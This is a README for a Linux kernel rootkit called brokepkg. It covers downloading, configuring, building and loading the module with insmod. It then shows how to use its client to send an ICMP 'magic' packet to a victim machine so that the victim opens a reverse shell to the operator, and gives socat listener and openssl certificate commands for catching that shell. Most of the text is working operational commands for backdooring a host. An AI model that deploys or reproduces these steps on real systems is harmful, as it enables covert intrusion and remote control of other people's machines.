# Brokepkg installation

> hardest has ever been, the priv esc, now is easy

## Download

You first need download the code, you can do this with git, curl, wget and others  
Here are some examples:

```bash
# Traditional method, install with git
R3tr0@broke:~$ git clone https://github.com/R3tr074/brokepkg

# Now install with wget as tarball
R3tr0@broke:~$ wget https://github.com/R3tr074/brokepkg/tarball/master -qO brokepkg.tar.gz
R3tr0@broke:~$ tar xf brokepkg.tar.gz

# And install with curl as zip
R3tr0@broke:~$ curl https://github.com/R3tr074/brokepkg/archive/master.zip -Lso brokepkg.zip
R3tr0@broke:~$ unzip brokepkg.zip
```

## Dependencies

Brokepkg uses a script to install dependencies (you can see it [here](https://github.com/R3tr074/brokepkg/blob/master/scripts/dependencies.sh)), making your life much simpler.

> The script only requires bash to be installed, it's usually installed by default, but it's good to mention

```bash
# Work to debian, fedora, centOS, arch, alpine and others
root@broke:~# make deps

# just call script (same "make deps")
root@broke:~# bash ./scripts/dependencies.sh
```

## Configuration

Similar to dependencies, Brokepkg has a script for creating its configurations (you can see it [here](https://github.com/R3tr074/brokepkg/blob/master/scripts/config.sh)), again making your life simpler.

Answer the questions and ready :D

```bash
root@broke:~# make config
▬▬▬▬▬ ▬▬▬▬▬ ▬▬▬▬▬ ▬▬▬▬▬ ▬▬▬▬▬ ▬▬▬▬▬
,d8  b.d88b,
8888  888888
'Y888  888Y'
  'Y88  Y'   // Written by R3tr0
    'Y'
▬▬▬▬▬ ▬▬▬▬▬ ▬▬▬▬▬ ▬▬▬▬▬ ▬▬▬▬▬ ▬▬▬▬▬

Magic value(ex: br0k3): br0k3
Magic number(ex: 1111): 1111
Magic prefix(ex: br0k3): br0k3
Active debug?(y/n): y
▬▬▬▬▬ ▬▬▬▬▬ ▬▬▬▬▬ ▬▬▬▬▬ ▬▬▬▬▬ ▬▬▬▬▬
config.h content:
#define DEBUG
#define PREFIX "br0k3"
#define MAGIC_VALUE "br0k3"
#define MAGIC_NUMBER 1111
▬▬▬▬▬ ▬▬▬▬▬ ▬▬▬▬▬ ▬▬▬▬▬ ▬▬▬▬▬ ▬▬▬▬▬
[+] Configurate with success
```

## Building

After setting up your configuration, just run `make` and it should build everything you need!

## Installation

After configure and build brokepkg, to load, you can run some this:

```bash
root@broke:~# make install # just call "./scripts/install.sh"
root@broke:~# insmod brokepkg.ko
```

# CLI

## How client work?

The brokecli send a icmp packet with the password, defined in [backdoor header](https://github.com/R3tr074/brokepkg/blob/752ed8e8a793e9b0532a5f8b8cb08ebd5b2d072c/include/backdoor.h#L7), magic number, also defined in the defined in [backdoor header](https://github.com/R3tr074/brokepkg/blob/752ed8e8a793e9b0532a5f8b8cb08ebd5b2d072c/include/backdoor.h#L9), host and port to receive reverse shell.

## Building

You can build de cli tool typing `make client` in root dir, the builded binary can be founded in `./userland/brokecli`

---

## Usage

```bash
root@broke:~# ./userland/brokecli
use:
./userland/brokecli -s [target] -l [rev shell host] -p [rev shell port] -m [magic number] -k [pass/magic value] [-q to just send packet, optional]
example:
./userland/brokecli -s 127.0.0.1 -l 127.0.0.1 -p 1515 -m 9995 -k br0k3
```

The `target` is victim machine IP/host, reverse shell host/port are obviously where the shell gonna spawned, the pass are value defined in `MAGIC_NUMBER`.

<img src="https://www.imagemhost.com.br/images/2021/04/07/client_commented.png"/>

To use with ngrok is necessary 2 terminals, 1 to lister and other to send the packet, as in the example:

<img src="https://i.postimg.cc/hPkPzgnx/ngrok-example.png"/>

The lister use the socat, this mode:

```bash
socat file:`tty`,raw,echo=0 openssl-listen:<port to listen>,cert=<path to .pem file>,verify=0,fork
```

The client necessarily needs to have .pem, if you need create one run this:

```bash
openssl req -newkey rsa:2048 -nodes -keyout /tmp/brokepkg.key -x509 -days 1000 -subj '/CN=www.mydom.com/O=My Company Name LTD./C=US' -out /tmp/brokepkg.crt
cat /tmp/brokepkg.{key,crt} > /tmp/brokepkg.pem
```

> Not forget use `-q` flag in your terminal to not crash if you use with the ngrok.
